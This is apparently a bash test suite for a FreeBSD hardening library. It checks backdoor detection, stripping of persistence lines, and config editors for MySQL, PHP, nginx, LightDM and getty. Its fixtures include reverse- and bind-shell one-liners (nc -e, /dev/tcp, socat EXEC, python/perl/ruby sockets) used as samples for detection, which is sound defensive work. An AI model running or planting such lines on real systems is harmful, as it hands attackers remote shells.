#!/usr/bin/env bash
# freebsd/tests/test-persist.sh - offline tests of freebsd/lib/persist.sh (backdoor regexes, INI/flat-file editors).
# Usage: bash freebsd/tests/test-persist.sh
set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CP_STATE_DIR=$(mktemp -d); export CP_STATE_DIR
trap 'rm -rf "$CP_STATE_DIR"' EXIT
. "$HERE/../lib/common.sh"
. "$HERE/../lib/persist.sh"
T=$CP_STATE_DIR
PASS=0; FAIL=0
eq() { if [[ $2 == "$3" ]]; then PASS=$((PASS+1)); else FAIL=$((FAIL+1)); printf 'FAIL %s\n  expected: %q\n  actual:   %q\n' "$1" "$2" "$3"; fi; }
bd() { printf '%s\n' "$1" >"$T/x"; backdoor_lines "$T/x" >/dev/null && echo yes || echo no; }

# ---------- backdoor detection ----------
eq "bluefire rc.local line" yes "$(bd '(nc -lk 127.0.0.1 4444 >/dev/null 2>&1 &)')"
eq "bluefire cron line" yes "$(bd "*/2 * * * * root pgrep -f 'nc -lk 127.0.0.1 31337' >/dev/null || nc -lk 127.0.0.1 31337 >/dev/null 2>&1")"
eq "nc -e" yes "$(bd 'nc 10.0.0.5 9001 -e /bin/sh')"
eq "ncat listen" yes "$(bd '/usr/local/bin/ncat -l -p 8888 --exec /bin/sh')"
eq "socat" yes "$(bd 'socat TCP-LISTEN:7777,fork EXEC:/bin/sh')"
eq "dev tcp" yes "$(bd 'bash -i >& /dev/tcp/10.0.0.1/4242 0>&1')"
eq "python socket" yes "$(bd "python3 -c 'import socket,subprocess;s=socket.socket()'")"
eq "perl with a module option" yes "$(bd "perl -MIO -e 'new IO::Socket::INET(1)'")"
eq "ruby -rsocket" yes "$(bd "ruby -rsocket -e 'c=TCPSocket.new(1)'")"
eq "python3 -u -c" yes "$(bd "python3 -u -c 'import socket'")"
eq "php -c names a settings file" no "$(bd 'php -c /usr/local/etc/php.ini /usr/local/www/app/socket-cron.php')"
eq "a server with a socket option" no "$(bd 'python3 -u /srv/app/run.py -c app.conf --bind unix:/var/run/app.socket')"
eq "commented" no "$(bd '# nc -lk 4444')"
eq "plain profile line" no "$(bd 'BLOCKSIZE=K;	export BLOCKSIZE')"
eq "sync command" no "$(bd 'rsync -av /src /dst')"
eq "func name with nc" no "$(bd 'func -l')"
eq "echo of nc in word" no "$(bd 'sync -l')"
cat >"$T/profile" <<'EOF'
# System-wide .profile file for sh(1).
BLOCKSIZE=K;	export BLOCKSIZE
(nc -lk 127.0.0.1 5555 >/dev/null 2>&1 &) 2>/dev/null
EOF
eq "strip keeps rest" $'# System-wide .profile file for sh(1).\nBLOCKSIZE=K;\texport BLOCKSIZE' "$(strip_backdoor_stream "$T/profile")"
printf '#!/bin/sh\n(nc -lk 127.0.0.1 4444 >/dev/null 2>&1 &)\n' >"$T/rc.local"
strip_backdoor_stream "$T/rc.local" >"$T/rc2"
has_active_lines "$T/rc2"; eq "rc.local empty after strip" 1 $?
has_active_lines "$T/rc.local"; eq "rc.local active before" 0 $?

printf 'kld_list="linux64 if_tap.ko /boot/modules/x.ko"  # note\nkld_list=if_tap\n' >"$T/kld"
eq "kld_list without a module" 'kld_list="linux64 /boot/modules/x.ko"  # note|kld_list=|' "$(kld_off_stream "$T/kld" if_tap | tr '\n' '|')"
eq "kld_list of every line" "linux64 if_tap.ko /boot/modules/x.ko if_tap" "$(kld_list_all "$T/kld" | sed 's/ $//')"
[[ "nc" =~ $LISTENER_PROG_RE ]] && r=yes || r=no; eq "listener prog nc" yes $r
[[ "python3.11" =~ $LISTENER_PROG_RE ]] && r=yes || r=no; eq "listener prog python" yes $r
[[ "sshd" =~ $LISTENER_PROG_RE ]] && r=yes || r=no; eq "listener prog sshd" no $r

# ---------- INI ----------
cat >"$T/my.cnf" <<'EOF'
[client]
port = 3306

[mysqld]
#bind-address = 127.0.0.1
local-infile = 1
port = 3306

[mysqldump]
quick
EOF
eq "ini_get" 1 "$(ini_get "$T/my.cnf" mysqld local-infile)"
eq "ini_get absent" "" "$(ini_get "$T/my.cnf" client local-infile)"
ini_kv_set_stream "$T/my.cnf" mysqld local-infile 0 " = " >"$T/m1"
eq "ini_set replace" 0 "$(ini_get "$T/m1" mysqld local-infile)"
ini_kv_set_stream "$T/m1" mysqld bind-address 127.0.0.1 " = " >"$T/m2"
eq "ini_set from comment" 127.0.0.1 "$(ini_get "$T/m2" mysqld bind-address)"
eq "ini_set comment replaced in place" "bind-address = 127.0.0.1" "$(sed -n 5p "$T/m2")"
ini_kv_set_stream "$T/m2" mysqld skip-name-resolve 1 " = " >"$T/m3"
eq "ini_set add in section" 1 "$(ini_get "$T/m3" mysqld skip-name-resolve)"
eq "ini_set add before blank" "skip-name-resolve = 1" "$(sed -n 8p "$T/m3")"
ini_kv_set_stream "$T/m3" 'Seat:*' allow-guest false >"$T/m4"
eq "ini_set new section" $'[Seat:*]\nallow-guest=false' "$(tail -2 "$T/m4")"
eq "ini other sections kept" 3306 "$(ini_get "$T/m4" client port)"
cat >"$T/lightdm.conf" <<'EOF'
[LightDM]
[Seat:*]
#greeter-hide-users=false
allow-guest=true
autologin-user=student
EOF
ini_kv_set_stream "$T/lightdm.conf" 'Seat:*' allow-guest false >"$T/l1"
ini_kv_set_stream "$T/l1" 'Seat:*' greeter-hide-users true >"$T/l2"
eq "lightdm guest" false "$(ini_get "$T/l2" 'Seat:*' allow-guest)"
eq "lightdm hide" true "$(ini_get "$T/l2" 'Seat:*' greeter-hide-users)"
eq "lightdm autologin kept" student "$(ini_get "$T/l2" 'Seat:*' autologin-user)"

# ---------- flat files ----------
cat >"$T/php.ini" <<'EOF'
[PHP]
; expose_php = On
expose_php = On
allow_url_include=On
EOF
eq "flat_get" On "$(flat_get "$T/php.ini" expose_php)"
eq "flat_get nospace" On "$(flat_get "$T/php.ini" allow_url_include)"
flat_set_stream "$T/php.ini" expose_php "expose_php = Off" >"$T/p1"
eq "flat_set active" Off "$(flat_get "$T/p1" expose_php)"
eq "flat_set keeps comment" "; expose_php = On" "$(sed -n 2p "$T/p1")"
flat_set_stream "$T/p1" display_errors "display_errors = Off" >"$T/p2"
eq "flat_set append" "display_errors = Off" "$(tail -1 "$T/p2")"
printf '#anonymous_enable=NO\nlocal_enable=YES\n' >"$T/vs"
flat_set_stream "$T/vs" anonymous_enable "anonymous_enable=NO" >"$T/v1"
eq "flat_set uses comment" $'anonymous_enable=NO\nlocal_enable=YES' "$(cat "$T/v1")"
printf 'ServerTokens Full\nServerSignature On\n' >"$T/httpd"
eq "flat_get apache" Full "$(flat_get "$T/httpd" servertokens)"
eq "flat_set apache" "ServerTokens Prod" "$(flat_set_stream "$T/httpd" ServerTokens "ServerTokens Prod" | head -1)"

# ---------- nginx ----------
cat >"$T/nginx.conf" <<'EOF'
worker_processes  1;
http {
    include       mime.types;
    server {
        listen 80;
    }
}
EOF
nginx_tokens_off "$T/nginx.conf"; eq "nginx tokens not off" 1 $?
nginx_tokens_stream "$T/nginx.conf" >"$T/n1"
nginx_tokens_off "$T/n1"; eq "nginx tokens off" 0 $?
eq "nginx line placed" "    server_tokens off;" "$(sed -n 3p "$T/n1")"
sed 's/listen 80;/listen 80; server_tokens on;/' "$T/nginx.conf" >"$T/n2"
eq "nginx inline replaced" "        listen 80; server_tokens off;" "$(nginx_tokens_stream "$T/n2" | grep server_tokens)"


# ---------- start-up file lines that run a program from no package ----------
mkdir -p "$T/lx"; : >"$T/lx/helper"; chmod 755 "$T/lx/helper"; : >"$T/lx/data"; chmod 644 "$T/lx/data"
is_pkg_file() { [[ $1 != "$T/lx/"* ]]; }
is_protected_path() { return 1; }
unflag() { :; }; backup_file() { :; }
eq "rc line runs unowned exec" "$T/lx/helper" "$(rc_unowned_exec "( $T/lx/helper >& /dev/null & )")"
eq "rc line reading a plain file is kept" "" "$(rc_unowned_exec "source $T/lx/data")"
eq "rc line with packaged program is kept" "" "$(rc_unowned_exec 'set path = (/sbin /bin /usr/sbin /usr/bin)')"
printf '%s\n' '# csh.cshrc' 'alias h history 25' "( $T/lx/helper >& /dev/null & )" 'set prompt = "%n@%m:%~ %# "' >"$T/cshrc"
rc_comment_exec "$T/cshrc"
eq "rc line commented, rest kept" "# disabled by cp scripts: ( $T/lx/helper >& /dev/null & )" "$(sed -n 3p "$T/cshrc")"
eq "rc other lines untouched" 'alias h history 25|set prompt = "%n@%m:%~ %# "' "$(sed -n '2p;4p' "$T/cshrc" | paste -sd'|' -)"

# ---------- what a line runs ----------
progs() { progs_run "$1" | tr '\n' ' '; }
eq "output and input files are no programs" "" "$(progs "tar -czf $T/lx/data /x >>$T/lx/helper 2>&1")"
eq "a script handed to a shell" "/bin/sh $T/lx/data " "$(progs "/bin/sh -x $T/lx/data &")"
eq "quotes, && and backticks" "$T/lx/helper " "$(progs "sh -c '$T/lx/helper'")"; eq "&&" "$T/lx/helper " "$(progs "cd /&&$T/lx/helper")"; eq "backtick" "$T/lx/helper " "$(progs "x=\`$T/lx/helper\`")"
eq "a file that is only tested" "" "$(progs "if [ -x $T/lx/helper ]; then")"; eq "tested, then run" "$T/lx/helper " "$(progs "[ -x $T/lx/helper ] && $T/lx/helper")"
eq "run inside a test" "$T/lx/helper " "$(progs "[ -n \"\$($T/lx/helper)\" ] && :")"
eq "script of a command line" "/srv/x.py" "$(script_arg 'python3.11 -u -W ignore /srv/x.py --db /srv/x.db')"; eq "code on the command line" "" "$(script_arg 'python3.11 -uc import /srv/x.py')"
eq "php -S with a router" "/srv/r.php" "$(script_arg '/usr/local/bin/php -S 0.0.0.0:80 -t /srv/www /srv/r.php')"; eq "perl -I" "/x.pl" "$(script_arg 'perl -w -I /lib /x.pl')"

# ---------- switching lines off in shell files ----------
off() { printf '%s\n' "$1" >"$T/off"; shift; off_write "$@" >/dev/null; tr '\n' '|' <"$T/off"; }
eq "a block whose body goes" 'if true; then|:|# disabled by cp scripts:   /x|fi|' "$(off $'if true; then\n  /x\nfi' sh "$T/off" '  /x')"
eq "a block whose first line goes too" '# disabled by cp scripts: while /x; do|# disabled by cp scripts:   sleep 1|# disabled by cp scripts: done &|a=1|' "$(off $'while /x; do\n  sleep 1\ndone &\na=1' sh "$T/off" 'while /x; do' '  sleep 1')"
eq "a block with other commands stays, and is named" 'while /x; do|  y|done|' "$(off $'while /x; do\n  y\ndone' sh "$T/off" 'while /x; do')"
eq "settings around a listener stay" 'a="1 2"|b=3|c=4|' "$(off 'a="1 2"; b=3; (nc -l 1 &); c=4' drop "$T/off" 'a="1 2"; b=3; (nc -l 1 &); c=4')"
eq "continued lines go together" '# disabled by cp scripts: /x \|# disabled by cp scripts:   y|z|' "$(off $'/x \\\n  y\nz' sh "$T/off" '  y')"
eq "csh files: the line alone" '# disabled by cp scripts: ( /x & )|set a = (b)|' "$(cp "$T/off" "$T/x.cshrc"; printf '( /x & )\nset a = (b)\n' >"$T/x.cshrc"; off_write sh "$T/x.cshrc" '( /x & )'; tr '\n' '|' <"$T/x.cshrc")"
printf 'case $1 in\nx) echo /y ;;\nesac; /x)\n' >"$T/bad"; cp "$T/bad" "$T/bad2"; off_write sh "$T/bad" 'nothing' >/dev/null; eq "nothing to do: failure, file untouched" "1 0" "$? $(cmp -s "$T/bad" "$T/bad2"; echo $?)"

eq "a setting after && does not hang on the program" '[ -x /x ] &&|:|# disabled by cp scripts: /x|a=1|' "$(off $'[ -x /x ] &&\n/x\na=1' sh "$T/off" '/x')"
eq "the rest of a pipe goes too" '# disabled by cp scripts: /x ||# disabled by cp scripts: sh|a=1|' "$(off $'/x |\nsh\na=1' sh "$T/off" '/x |')"
eq "one line that has to stay does not keep the others" 'if y|then /x|fi|# disabled by cp scripts: /z|' "$(off $'if y\nthen /x\nfi\n/z' sh "$T/off" 'then /x' '/z')"
eq "an elif stays: its commands would join the branch above" 'if y; then|a=1|elif /x; then|a=2|fi|' "$(off $'if y; then\na=1\nelif /x; then\na=2\nfi' sh "$T/off" 'elif /x; then')"
eq "values that are one command" "h. 1 1" "$(rc_subst_value 'k="$(/x & echo h.)"') $(rc_subst_value 'k="$(/x; echo a) $(/y; echo b)"'; echo $?) $(rc_subst_value 'k="inet $(/x; echo a) up"'; echo $?)"
eq "netcat runs no script" "|/x" "$(listener_script ncat 'ncat -lk -e /bin/sh 4')|$(listener_script sh 'sh /x')"

# ---------- a snippet inside one nginx server block says nothing about the others ----------
mkdir -p "$T/ng/s"; printf 'http {\n include s/top.conf;\n server { include "s/in*.conf"; }\n}\n' >"$T/ng/nginx.conf"; echo 'server_tokens off;' >"$T/ng/s/in.conf"; echo '# none' >"$T/ng/s/top.conf"
eq "nginx: only inside a server" "inner off" "$(nginx_state "$T/ng/nginx.conf" "$T/ng")"; echo 'server_tokens off;' >"$T/ng/s/top.conf"; eq "nginx: in the http block" "inner off|top off|" "$(nginx_state "$T/ng/nginx.conf" "$T/ng" | sort | tr '\n' '|')"

# ---------- getty, console ----------
printf 'default:\\\n\t:al=root:lc:\nP|Pc|Pc console:\\\n\t:ht:np:\nkiosk|kiosk login:al=me:\nown:al=eve:tc=Pc:\n' >"$T/gt"
printf 'ttyv0\t"/usr/libexec/getty Pc"\txterm\ton secure\nttyv1\t"/usr/libexec/getty kiosk"\txterm\ton secure\nttyv2\t"/usr/libexec/getty nosuch"\txterm\ton secure\n' >"$T/tt"
eq "al= of the default entry counts for every class" "ttyv0 root|ttyv1 me|ttyv2 root|" "$(ttys_al "$T/tt" "$T/gt" | tr '\n' '|')"
gettytab_al_stream "$T/gt" me >"$T/gt2"; eq "... and is taken out there" "ttyv1 me|" "$(ttys_al "$T/tt" "$T/gt2" | tr '\n' '|')"; eq "an entry of its own stays" 1 "$(grep -c '^own:al=eve' "$T/gt2")"
for x in 'console none unknown off secure' 'console none unknown secure off' 'console	none	unknown	off secure # single user' '#console none unknown off insecure'; do
  printf '%s\n' "$x" >"$T/tt"; s1=$(console_state "$T/tt"); console_insecure_stream "$T/tt" >"$T/tt2"; eq "console: $x" "no insecure" "$([[ $s1 == insecure ]] && echo yes || echo no) $(console_state "$T/tt2")"; done
printf 'console none unknown off insecure # not secure\n' >"$T/tt"; eq "console: insecure already" insecure "$(console_state "$T/tt")"

# ---------- a listener only this machine can reach ----------
printf 'import http.server\n' >"$T/app.py"; printf '#!/bin/sh\nnc -l 127.0.0.1 4444 | sh\n' >"$T/shell.sh"
ll() { ( listeners() { printf "$S"; }; local_listener "$@" && echo left || echo act ); }
S='tcp4\t127.0.0.1:5000\tpython3.11\t7\twww\ntcp4\t*:80\tnginx\t8\twww\n'; eq "an application on 127.0.0.1" left "$(ll 7 python3.11 "python3.11 $T/app.py" "$T/app.py")"
S='tcp6\t[::1]:5000\tnode\t7\twww\n'; eq "on ::1" left "$(ll 7 node 'node server.js' server.js)"
S='tcp4\t127.0.0.1:5000\tpython3.11\t7\twww\ntcp4\t*:5001\tpython3.11\t7\twww\n'; eq "a second socket open to the network" act "$(ll 7 python3.11 "python3.11 $T/app.py" "$T/app.py")"
S='tcp4\t127.0.0.1:4444\tsh\t7\troot\n'; eq "a script that hands out a shell" act "$(ll 7 sh "sh $T/shell.sh" "$T/shell.sh")"
eq "inline code with a socket" act "$(ll 7 python3.11 'python3.11 -c import socket,pty;s=socket.socket()' '')"; eq "netcat" act "$(ll 7 nc 'nc -l 127.0.0.1 4444' '')"

printf '\n%d passed, %d failed\n' "$PASS" "$FAIL"
(( FAIL == 0 ))
